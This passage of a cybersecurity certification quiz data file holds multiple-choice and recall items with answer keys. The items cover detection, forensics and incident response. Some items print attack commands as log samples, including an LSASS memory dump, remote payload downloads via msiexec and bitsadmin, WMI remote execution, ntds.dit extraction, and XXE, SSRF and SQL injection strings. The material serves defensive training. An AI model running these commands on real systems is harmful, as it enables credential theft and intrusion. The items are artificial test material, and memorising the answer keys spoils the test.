        "Squiblydoo Proxy Execution (Signed Binary Proxy Execution via regsvr32.exe)",
        "ARP Cache Poisoning",
        "BGP Route Hijacking",
        "VLAN Hopping"
      ],
      answerIndex: 0,
      explanation: "`regsvr32.exe` with `/i:http... scrobj.dll` fetches and executes remote COM scriptlets in memory without touching disk."
    },
    {
      id: "cysa-188",
      domain: "Threat Hunting & IOCs",
      type: "mc",
      prompt: "Which MITRE ATT&CK technique involves an adversary planting a malicious compiled HTML Help file (.chm) or shortcut (.lnk) inside a shared network folder so any employee who opens it triggers payload execution?",
      options: [
        "Taint Shared Content (Lateral Movement via Network Shares)",
        "DNS Cache Poisoning",
        "SYN Flood",
        "MAC Flooding"
      ],
      answerIndex: 0,
      explanation: "Weaponizing shared files on public internal network drives lets attackers spread laterally when other users open the poisoned documents."
    },
    {
      id: "cysa-189",
      domain: "Threat Hunting & IOCs",
      type: "mc",
      prompt: "Which Windows forensic artifact records application execution history—including first run time, file size, and SHA-1 hash—inside `C:\\Windows\\AppCompat\\Programs\\Amcache.hve`?",
      options: [
        "Amcache Registry Hive",
        "Browser Cookie Jar",
        "Print Spooler Queue",
        "Hosts File"
      ],
      answerIndex: 0,
      explanation: "Amcache stores SHA-1 hashes and execution metadata for binaries run on Windows, letting analysts cross-check deleted malware against threat intel."
    },
    {
      id: "cysa-190",
      domain: "Vulnerability Management",
      type: "mc",
      prompt: "Which vulnerability management workflow verifies that a remediated CVE is genuinely closed—rather than merely hidden by a temporarily offline server or firewall rule—after patching?",
      options: [
        "Authenticated Rescan / Remediation Verification Scan",
        "Unauthenticated External Ping Sweep",
        "Tabletop Executive Walkthrough",
        "Data Tokenization"
      ],
      answerIndex: 0,
      explanation: "Running a targeted authenticated rescan confirms the updated package or registry patch is actually active on the host."
    },
    {
      id: "cysa-191",
      domain: "Vulnerability Management",
      type: "mc",
      prompt: "A web application security assessment reveals that a GraphQL API allows unlimited nested queries and schema introspection in production, enabling attackers to map internal data types and exhaust server CPU. What is the remediation?",
      options: [
        "Disable GraphQL introspection in production and enforce query depth and rate limits",
        "Expose the database directly on TCP port 3306",
        "Disable HTTPS TLS encryption",
        "Store admin passwords in GraphQL comments"
      ],
      answerIndex: 0,
      explanation: "Disabling production introspection and capping query complexity prevents schema enumeration and resource-exhaustion DoS."
    },
    {
      id: "cysa-192",
      domain: "Vulnerability Management",
      type: "mc",
      prompt: "Which software supply-chain vulnerability finding flags a build pipeline that pulls dependencies from a public package registry (npm or PyPI) using the same name as an internal private package with a higher version number?",
      options: [
        "Dependency Confusion Attack",
        "ARP Spoofing",
        "SYN Flood",
        "Bluejacking"
      ],
      answerIndex: 0,
      explanation: "Dependency confusion tricks package managers into downloading a malicious public package over an internal private library."
    },
    {
      id: "cysa-193",
      domain: "Incident Response",
      type: "mc",
      prompt: "During an incident involving a suspected insider downloading customer records to a personal USB drive, which order of actions preserves both technical evidence and legal defensibility?",
      options: [
        "Preserve SIEM/DLP logs and capture disk/registry artifacts (USBSTOR, LNK, Shellbags) under chain of custody before confronting the suspect",
        "Immediately wipe the employee's laptop and reimage it for a new hire",
        "Email the suspect asking them to delete the files themselves",
        "Disable all audit logging on the file server"
      ],
      answerIndex: 0,
      explanation: "Securing volatile and disk artifacts quietly under chain of custody prevents the insider from destroying evidence before HR/legal action."
    },
    {
      id: "cysa-194",
      domain: "Incident Response",
      type: "mc",
      prompt: "Which containment step should be taken when an attacker has compromised a domain service account via Kerberoasting and used it to create rogue scheduled tasks across multiple servers?",
      options: [
        "Reset the compromised service account password (with a strong random password), revoke active Kerberos tickets, and remove the malicious scheduled tasks",
        "Simply reboot one workstation without changing passwords",
        "Delete the Domain Controller's NTDS.dit file",
        "Disable Windows Firewall across all servers"
      ],
      answerIndex: 0,
      explanation: "Resetting the compromised credential with a long random password invalidates cracked hashes and stops new service tickets from being requested."
    },
    {
      id: "cysa-195",
      domain: "Security Operations & Logs",
      type: "mc",
      prompt: "Which security analytics technique tracks the sequence of MITRE ATT&CK stages across multiple low-severity alerts to surface a high-confidence incident?",
      options: [
        "Multi-Stage Kill-Chain / Attack Graph Correlation",
        "Single-Packet Stateless Drop",
        "Disk Defragmentation",
        "DHCP Lease Renewal"
      ],
      answerIndex: 0,
      explanation: "Chaining individually noisy events into an end-to-end attack progression dramatically increases SOC detection accuracy."
    },
    {
      id: "cysa-196",
      domain: "Windows Event Triage",
      type: "recall",
      prompt: "Type the Windows Security Event ID logged when a network file share object is accessed (useful for spotting lateral SMB enumeration):",
      answers: ["5140"],
      explanation: "Event ID 5140 logs access to network shares such as ADMIN$, C$, and IPC$ during lateral movement."
    },
    {
      id: "cysa-197",
      domain: "Windows Event Triage",
      type: "recall",
      prompt: "Type the Sysmon Event ID generated when process tampering or hollowing occurs (ProcessTampering):",
      answers: ["25"],
      explanation: "Sysmon Event ID 25 detects image replacement techniques like process hollowing."
    },
    {
      id: "cysa-198",
      domain: "Windows Event Triage",
      type: "recall",
      prompt: "Type the Windows Security Event ID logged when a Domain Controller validates NTLM credentials (useful for tracking Pass-the-Hash):",
      answers: ["4776"],
      explanation: "Event ID 4776 logs NTLM credential validation on Domain Controllers, helping spot Pass-the-Hash and NTLM brute-forcing."
    },
     {
      id: "cysa-199",
      domain: "Security Operations & Logs",
      type: "mc",
      prompt: "Review the Windows command-line telemetry below. Which credential dumping technique is the attacker executing?",
      snippet: `rundll32.exe C:\\Windows\\System32\\comsvcs.dll, MiniDump 624 C:\\Temp\\lsass.dmp full`,
      options: [
        "Dumping LSASS Process Memory via Built-In comsvcs.dll LOLBin",
        "Exporting Windows Firewall Rules",
        "Creating a New Active Directory User",
        "Flushing Local DNS Cache"
      ],
      answerIndex: 0,
      explanation: "Abusing `comsvcs.dll` `MiniDump` creates a full memory dump of the LSASS PID (`624`) without dropping third-party tools like Mimikatz."
    },
    {
      id: "cysa-200",
      domain: "Security Operations & Logs",
      type: "mc",
      prompt: "Review the outbound HTTP proxy log below. An internal server makes HTTP GET requests containing Base64-encoded system hostnames inside the `Cookie` header every 45 seconds. What is this?",
      snippet: `GET /assets/logo.png HTTP/1.1 | Host: cdn-static.example.org | Cookie: session=REVTS1RPUC05OUEx`,
      options: [
        "Covert C2 Beaconing and Data Exfiltration Hidden Inside HTTP Cookie Headers",
        "Normal Browser Image Caching",
        "Authorized Windows Update Check",
        "Standard ARP Broadcast"
      ],
      answerIndex: 0,
      explanation: "Attackers frequently smuggle encoded host telemetry or exfiltrated data inside HTTP headers (`Cookie`, `User-Agent`, `Referer`) disguised as static asset fetches."
    },
    {
      id: "cysa-201",
      domain: "Security Operations & Logs",
      type: "mc",
      prompt: "Review the Linux web server log snippet below. Which vulnerability is being exploited?",
      snippet: `GET /api/profile?xml=%3C!DOCTYPE%20foo%20[%3C!ENTITY%20xxe%20SYSTEM%20%22file:///etc/passwd%22%3E]%3E HTTP/1.1`,
      options: [
        "XML External Entity (XXE) Injection",
        "Cross-Site Request Forgery (CSRF)",
        "Clickjacking",
        "Open Redirect"
      ],
      answerIndex: 0,
      explanation: "URL-decoded `<!DOCTYPE ... <!ENTITY xxe SYSTEM 'file:///etc/passwd'>>` attempts to make the XML parser read local server files."
    },
    {
      id: "cysa-202",
      domain: "Threat Hunting & IOCs",
      type: "mc",
      prompt: "During a threat hunt, an analyst spots `msiexec.exe /q /i http://198.51.100` in EDR process logs. Why is this flagged?",
      options: [
        "Silent Remote MSI Payload Execution via msiexec.exe LOLBin",
        "Standard Windows Defender Signature Update",
        "Local Printer Driver Installation from DVD",
        "Disk Defragmentation Utility"
      ],
      answerIndex: 0,
      explanation: "`msiexec.exe` with `/q` (quiet) and a remote HTTP URL downloads and executes malicious installer packages silently."
    },
    {
      id: "cysa-203",
      domain: "Threat Hunting & IOCs",
      type: "mc",
      prompt: "Which MITRE ATT&CK technique describes an adversary modifying a legitimate Windows service's binary path (`sc config ServiceName binPath= ...`) so the service executes a malicious payload with SYSTEM privileges on startup?",
      options: [
        "Create or Modify System Process: Windows Service",
        "DNS Cache Poisoning",
        "ARP Spoofing",
        "VLAN Hopping"
      ],
      answerIndex: 0,
      explanation: "Reconfiguring an existing Windows service `binPath` provides persistent SYSTEM-level execution without creating a brand-new service name."
    },
    {
      id: "cysa-204",
      domain: "Threat Hunting & IOCs",
      type: "mc",
      prompt: "Which Windows forensic artifact records background network data usage per application and user account inside `C:\\Windows\\System32\\sru\\SRUDB.dat` over the past 30–60 days?",
      options: [
        "SRUM (System Resource Usage Monitor)",
        "Hosts File",
        "Print Spooler Queue",
        "Browser Bookmarks"
      ],
      answerIndex: 0,
      explanation: "SRUM tracks exact bytes sent and received per executable, proving whether a specific malware binary exfiltrated large volumes of data."
    },
    {
      id: "cysa-205",
      domain: "Vulnerability Management",
      type: "mc",
      prompt: "Which vulnerability management concept prioritizes patching flaws that sit on internet-facing perimeter assets (like VPN appliances and firewalls) before internal isolated endpoints?",
      options: [
        "External Attack Surface Exposure Prioritization",
        "Alphabetical Hostname Ordering",
        "Security Through Obscurity",
        "Random Sampling"
      ],
      answerIndex: 0,
      explanation: "Internet-exposed edge devices are scanned and exploited within hours of CVE disclosure, making them top remediation priority."
    },
    {
      id: "cysa-206",
      domain: "Vulnerability Management",
      type: "mc",
      prompt: "A web security scan flags that an application's password reset endpoint returns 'Email address not found' for invalid users and 'Reset link sent' for valid users. What vulnerability is this?",
      options: [
        "Username / Account Enumeration",
        "SQL Injection",
        "Buffer Overflow",
        "ARP Cache Poisoning"
      ],
      answerIndex: 0,
      explanation: "Distinct response messages let attackers harvest valid user email lists for targeted phishing or password spraying; generic uniform responses remediate it."
    },
    {
      id: "cysa-207",
      domain: "Incident Response",
      type: "mc",
      prompt: "During a cloud incident in AWS, an analyst suspects an attacker escalated privileges using stolen IAM credentials. Which log source provides the authoritative audit trail of every IAM, EC2, and S3 management API call?",
      options: [
        "AWS CloudTrail",
        "VPC Flow Logs only",
        "Route 53 Public DNS Zone",
        "EC2 Instance Console Screenshot"
      ],
      answerIndex: 0,
      explanation: "CloudTrail records who made each API call, from which source IP, at what timestamp, and with which user agent."
    },
    {
      id: "cysa-208",
      domain: "Incident Response",
      type: "mc",
      prompt: "Which containment action should be executed immediately if an attacker deploys a rogue persistence OAuth enterprise application inside a tenant's Microsoft Entra ID (Azure AD) environment?",
      options: [
        "Revoke the OAuth application's service principal permissions, invalidate user refresh tokens, and audit sign-in logs",
        "Simply clear local browser cookies on one laptop",
        "Disable multi-factor authentication for all admins",
        "Delete the tenant's audit log history"
      ],
      answerIndex: 0,
      explanation: "Ill-intentioned OAuth apps retain API access to mail and OneDrive even after password resets until the enterprise app and refresh tokens are revoked."
    },
    {
      id: "cysa-209",
      domain: "Windows Event Triage",
      type: "recall",
      prompt: "Type the Windows Security Event ID logged when a directory service object is modified (`A directory service object was modified`, useful for tracking AdminSDHolder or GPO tampering):",
      answers: ["5136"],
      explanation: "Event ID 5136 logs modifications to Active Directory objects when Directory Service Changes auditing is enabled."
    },
    {
      id: "cysa-210",
      domain: "Windows Event Triage",
      type: "recall",
      prompt: "Type the Sysmon Event ID generated when a Windows Registry key or value is renamed (`RegistryEvent (Key and Value Rename)`):",
      answers: ["14"],
      explanation: "Sysmon Event ID 14 logs registry key and value renames alongside Event ID 12 (create/delete) and Event ID 13 (value set)."
    },
    {
      id: "cysa-211",
      domain: "Security Operations & Logs",
      type: "mc",
      prompt: "Review the Windows command-line telemetry below. Which credential access or discovery technique is being executed?",
      snippet: `cmdkey.exe /list`,
      options: [
        "Enumerating Stored Windows Credential Manager Vault Entries",
        "Deleting Volume Shadow Copies",
        "Clearing Windows Security Event Logs",
        "Disabling BitLocker Volume Encryption"
      ],
      answerIndex: 0,
      explanation: "`cmdkey /list` reveals saved RDP, SMB, and web credentials cached inside the user's Windows Credential Manager."
    },
    {
      id: "cysa-212",
      domain: "Security Operations & Logs",
      type: "mc",
      prompt: "Review the outbound network telemetry below: a Linux web server initiates an outbound TCP connection on port 4444 to an external IP (`198.51.100.88`) running `/bin/sh`. What is occurring?",
      snippet: `src=10.10.8.15 sport=49102 dst=198.51.100.88 dport=4444 proc=/bin/sh state=ESTABLISHED`,
      options: [
        "Interactive Reverse Shell Connection from Compromised Web Server",
        "Normal NTP Clock Synchronization",
        "Authorized DNS Zone Transfer",
        "Standard HTTPS Package Update"
      ],
      answerIndex: 0,
      explanation: "An outbound shell process (`/bin/sh`) connected to an external listener port like `4444` is a classic indicator of an active reverse shell."
    },
    {
      id: "cysa-213",
      domain: "Security Operations & Logs",
      type: "mc",
      prompt: "Review the HTTP access log entry below. Which injection attack is being attempted?",
      snippet: `GET /api/products?category=books' AND SLEEP(5)-- HTTP/1.1 -> Response Time: 5.04s`,
      options: [
        "Time-Based Blind SQL Injection",
        "Stored Cross-Site Scripting (XSS)",
        "Cross-Site Request Forgery (CSRF)",
        "Clickjacking"
      ],
      answerIndex: 0,
      explanation: "When injecting `AND SLEEP(5)--` causes a 5-second server response delay, the attacker confirms blind SQL injection even when errors are hidden."
    },
    {
      id: "cysa-214",
      domain: "Threat Hunting & IOCs",
      type: "mc",
      prompt: "During a threat hunt, an analyst spots `forfiles.exe /p c:\\windows\\system32 /m notepad.exe /c calc.exe` in EDR telemetry. Why is `forfiles.exe` monitored by defenders?",
      options: [
        "forfiles.exe is a Windows LOLBin abused for indirect command execution to bypass parent-child process detection rules",
        "forfiles.exe is exclusively used to format NTFS hard drives",
        "forfiles.exe is a Linux SSH daemon",
        "forfiles.exe only runs inside UEFI BIOS firmware"
      ],
      answerIndex: 0,
      explanation: "Attackers use `forfiles.exe /c` to spawn child commands under a trusted signed Windows utility."
    },
    {
      id: "cysa-215",
      domain: "Threat Hunting & IOCs",
      type: "mc",
      prompt: "Which MITRE ATT&CK technique describes an adversary exporting the Active Directory database (`ntds.dit`) and `SYSTEM` hive using `ntdsutil.exe` ('Install from Media' / IFM) to crack all domain password hashes offline?",
      options: [
        "OS Credential Dumping: NTDS (ntdsutil IFM Extraction)",
        "DNS Cache Poisoning",
        "ARP Spoofing",
        "SYN Flood"
      ],
      answerIndex: 0,
      explanation: "Using `ntdsutil 'ac i ntds' 'ifm' 'create full C:\\Temp'` creates a copy of `ntds.dit` and `SYSTEM` for offline hash extraction."
    },
    {
      id: "cysa-216",
      domain: "Threat Hunting & IOCs",
      type: "mc",
      prompt: "Which Windows forensic artifact tracks recent commands typed into the Windows Run dialog (`Win + R`) inside the user's `NTUSER.DAT` registry hive (`RunMRU`)?",
      options: [
        "RunMRU Registry Key",
        "Hosts File",
        "Print Spooler Queue",
        "Swap File Pagefile.sys"
      ],
      answerIndex: 0,
      explanation: "`HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Explorer\\RunMRU` records commands manually launched via the Run box."
    },
    {
      id: "cysa-217",
      domain: "Vulnerability Management",
      type: "mc",
      prompt: "Which vulnerability management metric or process identifies newly deployed cloud VMs, rogue shadow-IT servers, or subnets that are missing from your vulnerability scanner's asset inventory?",
      options: [
        "Asset Discovery & Scan Coverage Reconciliation",
        "Data Tokenization",
        "Key Escrow",
        "Split Tunneling"
      ],
      answerIndex: 0,
      explanation: "Comparing CMDB/cloud inventories against active scan targets prevents unmonitored blind spots from accumulating unpatched CVEs."
    },
    {
      id: "cysa-218",
      domain: "Vulnerability Management",
      type: "mc",
      prompt: "A web security scan flags that an authentication cookie is transmitted without the `Secure` attribute on a site that still accepts HTTP connections. What is the risk?",
      options: [
        "An on-path attacker on untrusted Wi-Fi can intercept the session cookie over plaintext HTTP",
        "SQL database tables are automatically dropped",
        "The server's BIOS firmware is overwritten",
        "ARP tables overflow on adjacent switches"
      ],
      answerIndex: 0,
      explanation: "The `Secure` flag ensures browsers only transmit the cookie over encrypted HTTPS connections."
    },
    {
      id: "cysa-219",
      domain: "Incident Response",
      type: "mc",
      prompt: "During a Linux intrusion investigation, an analyst suspects an attacker injected a malicious shared library into every running process via `/etc/ld.so.preload`. Which MITRE ATT&CK technique is this?",
      options: [
        "Dynamic Linker Hijacking (LD_PRELOAD Persistence / Rootkit)",
        "DNS Zone Transfer",
        "VLAN Hopping",
        "DHCP Exhaustion"
      ],
      answerIndex: 0,
      explanation: "Listing a malicious `.so` library in `/etc/ld.so.preload` forces the dynamic linker to load it into every dynamically linked process on the host."
    },
    {
      id: "cysa-220",
      domain: "Incident Response",
      type: "mc",
      prompt: "Which eradication step is critical after discovering that an attacker compromised a Domain Controller and obtained the `krbtgt` account hash to forge Golden Tickets?",
      options: [
        "Reset the krbtgt account password twice (waiting for AD replication between resets) to invalidate all forged Golden Tickets",
        "Simply reboot the Domain Controller once",
        "Clear the local browser cache on workstations",
        "Disable Kerberos authentication across the domain"
      ],
      answerIndex: 0,
      explanation: "Active Directory retains the current and one previous `krbtgt` password hash; resetting it twice purges the compromised hash."
    },
    {
      id: "cysa-221",
      domain: "Windows Event Triage",
      type: "recall",
      prompt: "Type the Windows Security Event ID logged when a new process is created with audit logging enabled (paired with command-line auditing to catch encoded PowerShell):",
      answers: ["4688"],
      explanation: "Event ID 4688 records new process creation in the Windows Security log."
    },
    {
      id: "cysa-222",
      domain: "Windows Event Triage",
      type: "recall",
      prompt: "Type the Sysmon Event ID generated when a Windows Registry object is created or deleted (`RegistryEvent (Object create and delete)`):",
      answers: ["12"],
      explanation: "Sysmon Event ID 12 logs registry key/value creation and deletion alongside Event ID 13 (value set) and Event ID 14 (rename)."
    },
     {
      id: "cysa-223",
      domain: "Security Operations & Logs",
      type: "mc",
      prompt: "Review the Windows command-line telemetry below. Which discovery technique is being executed?",
      snippet: `dsquery user -limit 0`,
      options: [
        "Enumerating All Active Directory User Accounts via dsquery",
        "Clearing Windows Defender Quarantine Logs",
        "Deleting Volume Shadow Copies",
        "Disabling Windows Firewall Profiles"
      ],
      answerIndex: 0,
      explanation: "`dsquery user -limit 0` dumps all user Distinguished Names from Active Directory during domain reconnaissance."
    },
    {
      id: "cysa-224",
      domain: "Security Operations & Logs",
      type: "mc",
      prompt: "Review the outbound network telemetry below: an internal host sends ICMP Echo Request packets containing varying 64-byte ASCII command payloads every 10 seconds to an external IP. What is this?",
      snippet: `proto=ICMP type=8 code=0 src=10.22.14.9 dst=198.51.100.88 payload="cmd:whoami"`,
      options: [
        "ICMP Tunneling / Covert Command and Control Channel",
        "Normal Windows Path MTU Discovery",
        "Standard ARP Address Resolution",
        "Authorized DHCP Lease Renewal"
      ],
      answerIndex: 0,
      explanation: "Encoding commands or exfiltrated data inside ICMP Echo Request/Reply data payloads bypasses firewalls that permit outbound ping."
    },
    {
      id: "cysa-225",
      domain: "Security Operations & Logs",
      type: "mc",
      prompt: "Review the HTTP access log entry below from a web application. Which attack is being attempted?",
      snippet: `GET /api/invoice?id=1001 AND 1=1 HTTP/1.1 (200 OK) vs GET /api/invoice?id=1001 AND 1=2 HTTP/1.1 (404 Not Found)`,
      options: [
        "Boolean-Based Blind SQL Injection",
        "Stored Cross-Site Scripting (XSS)",
        "Cross-Site Request Forgery (CSRF)",
        "Clickjacking"
      ],
      answerIndex: 0,
      explanation: "Comparing true (`1=1`) versus false (`1=2`) HTTP response differences allows attackers to infer database contents bit by bit."
    },
    {
      id: "cysa-226",
      domain: "Threat Hunting & IOCs",
      type: "mc",
      prompt: "During a threat hunt, an analyst spots `bitsadmin.exe /transfer job1 /download /priority normal http://198.51.100 C:\\Temp\\agent.exe` in EDR telemetry. Why is `bitsadmin.exe` monitored?",
      options: [
        "bitsadmin.exe is a Windows LOLBin abused to stealthily download payloads over HTTP/HTTPS in the background",
        "bitsadmin.exe is exclusively used to format USB flash drives",
        "bitsadmin.exe is a Linux kernel module",
        "bitsadmin.exe only runs during UEFI BIOS setup"
      ],
      answerIndex: 0,
      explanation: "Background Intelligent Transfer Service (`bitsadmin.exe` or PowerShell `Start-BitsTransfer`) is frequently abused for persistent file downloads."
    },
    {
      id: "cysa-227",
      domain: "Threat Hunting & IOCs",
      type: "mc",
      prompt: "Which MITRE ATT&CK technique describes an adversary installing a malicious DLL inside the Windows Print Spooler (`AddPrintProcessor` / `AddMonitor`) to gain persistent SYSTEM-level execution?",
      options: [
        "Boot or Logon Autostart Execution: Print Processors / Port Monitors",
        "DNS Cache Poisoning",
        "ARP Spoofing",
        "SYN Flood"
      ],
      answerIndex: 0,
      explanation: "Malicious print monitors or processors load automatically inside `spoolsv.exe` with `NT AUTHORITY\\SYSTEM` privileges at boot."
    },
    {
      id: "cysa-228",
      domain: "Threat Hunting & IOCs",
      type: "mc",
      prompt: "Which Windows forensic artifact records evidence of executed programs—including SHA-1 hashes, execution timestamps, and file paths—inside `C:\\Windows\\System32\\Tasks` or the `Schedule\\TaskCache` registry hive?",
      options: [
        "Scheduled Task XML Files & TaskCache Registry Keys",
        "Browser Favicon Cache",
        "Hosts File",
        "Swap File Pagefile.sys"
      ],
      answerIndex: 0,
      explanation: "Inspecting `TaskCache` registry entries and XML files reveals malicious scheduled tasks even if removed from the Task Scheduler GUI."
    },
    {
      id: "cysa-229",
      domain: "Vulnerability Management",
      type: "mc",
      prompt: "Which vulnerability management concept explains why a critical CVE on an isolated air-gapped lab server with zero sensitive data receives a lower internal remediation priority than a high-severity CVE on an internet-facing payment gateway?",
      options: [
        "Asset Criticality & Business Impact Context",
        "Alphabetical Server Sorting",
        "Security Through Obscurity",
        "Unauthenticated Ping Sweeping"
      ],
      answerIndex: 0,
      explanation: "Risk-based prioritization weighs asset exposure and business criticality alongside CVSS scores."
    },
    {
      id: "cysa-230",
      domain: "Vulnerability Management",
      type: "mc",
      prompt: "A web security scan flags that an application sets `Access-Control-Allow-Origin` by dynamically echoing whatever `Origin` header the client sends without checking an allowlist. What is this flaw?",
      options: [
        "Dynamic Origin Reflection CORS Vulnerability",
        "SQL Injection",
        "Buffer Overflow",
        "ARP Cache Poisoning"
      ],
      answerIndex: 0,
      explanation: "Blindly reflecting arbitrary `Origin` headers lets untrusted websites read cross-origin API responses in a victim's browser."
    },
    {
      id: "cysa-231",
      domain: "Incident Response",
      type: "mc",
      prompt: "During a Linux intrusion investigation, an analyst checks `~/.ssh/authorized_keys` across root and service accounts. Why is checking `authorized_keys` a mandatory eradication step?",
      options: [
        "Attackers routinely append their own SSH public key to maintain silent passwordless root/user persistence after initial compromise",
        "authorized_keys stores plaintext MySQL database passwords",
        "authorized_keys controls local firewall IPTables rules",
        "authorized_keys automatically wipes `/var/log`"
      ],
      answerIndex: 0,
      explanation: "Rogue SSH keys in `authorized_keys` allow attackers to log back in anytime until removed."
    },
    {
      id: "cysa-232",
      domain: "Incident Response",
      type: "mc",
      prompt: "Which forensic principle requires an analyst to document the exact command-line flags, tool versions, and timestamps used during evidence acquisition and analysis?",
      options: [
        "Repeatability & Forensic Documentation",
        "Data Tokenization",
        "Split Tunneling",
        "Key Escrow"
      ],
      answerIndex: 0,
      explanation: "Detailed forensic notes allow an independent examiner to reproduce findings and validate evidence integrity in court."
    },
    {
      id: "cysa-233",
      domain: "Security Operations & Logs",
      type: "mc",
      prompt: "Which network forensic indicator occurs when an internal host sends hundreds of DNS queries per second for unique subdomains under a single domain and receives NXDOMAIN replies for 98% of them?",
      snippet: `qname=a8f92k1p.example.org rcode=NXDOMAIN | qname=z3m7q9w2.example.org rcode=NXDOMAIN`,
      options: [
        "High NXDOMAIN Ratio from a Domain Generation Algorithm (DGA)",
        "Normal NTP Time Sync",
        "Authorized Active Directory Group Policy Refresh",
        "Standard ARP Broadcast"
      ],
      answerIndex: 0,
      explanation: "Malware cycling through DGA domains generates massive spikes of `NXDOMAIN` responses until it hits the one active C2 domain registered by the attacker."
    },
    {
      id: "cysa-234",
      domain: "Security Operations & Logs",
      type: "mc",
      prompt: "Which endpoint telemetry artifact tracks loaded browser extensions, download history, and visited malicious URLs during a phishing-to-malware root-cause investigation?",
      options: [
        "Browser SQLite History & Preferences Artifacts",
        "BIOS CMOS Battery Voltage Log",
        "RAID Controller Cache",
        "Switch Spanning Tree Table"
      ],
      answerIndex: 0,
      explanation: "Chromium and Firefox SQLite databases preserve exact download URLs, referrer chains, and timestamps showing how initial malware arrived."
    },
    {
      id: "cysa-235",
      domain: "Windows Event Triage",
      type: "recall",
      prompt: "Type the Windows Security Event ID logged when a user is removed from a security-enabled global group (`A member was removed from a security-enabled global group`):",
      answers: ["4729"],
      explanation: "Event ID 4729 tracks removals from global security groups (paired with 4728 for additions)."
    },
    {
      id: "cysa-236",
      domain: "Windows Event Triage",
      type: "recall",
      prompt: "Type the Sysmon Event ID generated when an error occurs within the Sysmon service itself (`SysmonError`, useful for spotting service tampering or resource exhaustion):",
      answers: ["255"],
      explanation: "Sysmon Event ID 255 logs Sysmon service errors or failures."
    },
    {
      id: "cysa-237",
      domain: "Windows Event Triage",
      type: "recall",
      prompt: "Type the Windows Security Event ID logged when a network share object is checked for detailed file/folder access (`A detailed file share object was accessed`, useful for tracking specific files opened over SMB):",
      answers: ["5145"],
      explanation: "Event ID 5145 records granular file-level access attempts over SMB shares (`RelativeTargetName`), helping confirm which files an attacker touched."
    },
     {
      id: "cysa-238",
      domain: "Security Operations & Logs",
      type: "mc",
      prompt: "Review the Windows command-line telemetry below. Which discovery technique is being executed?",
      snippet: `netstat.exe -ano`,
      options: [
        "Enumerating Active TCP/UDP Network Connections and Owning Process IDs (PIDs)",
        "Deleting Windows Shadow Copies",
        "Clearing Windows Security Audit Logs",
        "Disabling Windows Defender Firewall"
      ],
      answerIndex: 0,
      explanation: "`netstat -ano` displays active network connections, listening ports, and the associated PID (`-o`) so analysts or attackers can map ports to executables."
    },
    {
      id: "cysa-239",
      domain: "Security Operations & Logs",
      type: "mc",
      prompt: "Review the outbound HTTP proxy log snippet below. An internal workstation uploads a 120 MB password-protected `.7z` archive via HTTP PUT to an uncategorized cloud file-sharing API at 2:30 AM. What alert applies?",
      snippet: `PUT https://example.net HTTP/1.1 | bytes_out=125829120`,
      options: [
        "Suspected Data Exfiltration Over Web Services",
        "Normal Windows Defender Definition Update",
        "Authorized NTP Clock Synchronization",
        "Standard ARP Address Resolution"
      ],
      answerIndex: 0,
      explanation: "Large off-hours uploads of compressed archives to unsanctioned file-sharing domains are a classic data exfiltration indicator."
    },
    {
      id: "cysa-240",
      domain: "Security Operations & Logs",
      type: "mc",
      prompt: "Review the Linux web server log snippet below. Which vulnerability is being tested?",
      snippet: `GET /api/fetch?url=file:///etc/shadow HTTP/1.1`,
      options: [
        "Server-Side Request Forgery (SSRF) Using the file:// URI Scheme",
        "Cross-Site Request Forgery (CSRF)",
        "Clickjacking",
        "SYN Flood"
      ],
      answerIndex: 0,
      explanation: "When an SSRF-vulnerable endpoint fails to restrict URI schemes to `http://` or `https://`, attackers can use `file://` to read local files."
    },
    {
      id: "cysa-241",
      domain: "Threat Hunting & IOCs",
      type: "mc",
      prompt: "During a threat hunt, an analyst spots `wmic.exe /node:10.10.20.55 process call create \"powershell.exe -enc ...\"` in EDR telemetry. What activity is this?",
      options: [
        "Remote Lateral Execution via Windows Management Instrumentation (WMI)",
        "Local Disk Defragmentation",
        "Standard DHCP IP Lease Renewal",
        "Authorized DNS Zone Transfer"
      ],
      answerIndex: 0,
      explanation: "`wmic /node:... process call create` is a classic living-off-the-land technique for executing commands remotely across internal hosts."
    },
    {
      id: "cysa-242",
      domain: "Threat Hunting & IOCs",
      type: "mc",
      prompt: "Which MITRE ATT&CK technique describes an adversary modifying a Linux user's `~/.bashrc` or `/etc/profile` file so a malicious reverse shell launches automatically every time an administrator opens an interactive terminal?",
      options: [
        "Event Triggered Execution: Unix Shell Configuration Modification",
        "DNS Cache Poisoning",
        "ARP Spoofing",
        "VLAN Hopping"
      ],
      answerIndex: 0,
      explanation: "Adding commands to `.bashrc` or `/etc/profile` provides reliable persistence triggered whenever a user starts a shell session."
    },
    {
      id: "cysa-243",
      domain: "Threat Hunting & IOCs",
      type: "mc",
      prompt: "Which Windows forensic artifact stores evidence of deleted files moved to the Recycle Bin—specifically `$I` metadata files containing the original file path, file size, and deletion timestamp alongside `$R` data files?",
      options: [
        "Recycle Bin $I and $R Artifacts ($Recycle.Bin)",
        "Hosts File",
        "Print Spooler Queue",
        "DNS Resolver Cache"
      ],
      answerIndex: 0,
      explanation: "Parsing `$I` files inside `$Recycle.Bin\\<SID>\\` proves when a user or attacker deleted specific files and where they originally lived."
    },
    {
      id: "cysa-244",
      domain: "Vulnerability Management",
      type: "mc",
      prompt: "Which vulnerability management concept uses automated attack-path modeling to show how a low-severity flaw on a public web server chains with an internal IAM misconfiguration to reach a Domain Controller?",
      options: [
        "Attack Path Analysis / Chained Vulnerability Prioritization",
        "Alphabetical CVE Sorting",
        "Security Through Obscurity",
        "Unauthenticated Ping Sweeping"
      ],
      answerIndex: 0,
      explanation: "Attack path analysis reveals how seemingly medium-severity flaws combine into critical crown-jewel compromise paths."
    },
    {
      id: "cysa-245",
      domain: "Vulnerability Management",
      type: "mc",
      prompt: "A web application security scan reveals that an admin dashboard relies solely on client-side React/JavaScript route hiding without checking user roles on the backend API endpoints (`/api/admin/deleteUser`). What flaw is this?",
      options: [
        "Broken Function Level Authorization (Missing Server-Side Access Control)",
        "SQL Injection",
        "Buffer Overflow",
        "ARP Cache Poisoning"
      ],
      answerIndex: 0,
      explanation: "Hiding UI buttons in frontend JavaScript does not secure backend APIs; every API route must enforce role checks on the server."
    },
    {
      id: "cysa-246",
      domain: "Incident Response",
      type: "mc",
      prompt: "During a cloud breach investigation in Microsoft Azure / Entra ID, which log source records interactive and non-interactive user logins, MFA challenges, Conditional Access outcomes, and client IP addresses?",
      options: [
        "Entra ID Sign-In Logs",
        "Azure DNS Public Zone File",
        "Local Workstation Print Spooler Log",
        "Switch MAC Address Table"
      ],
      answerIndex: 0,
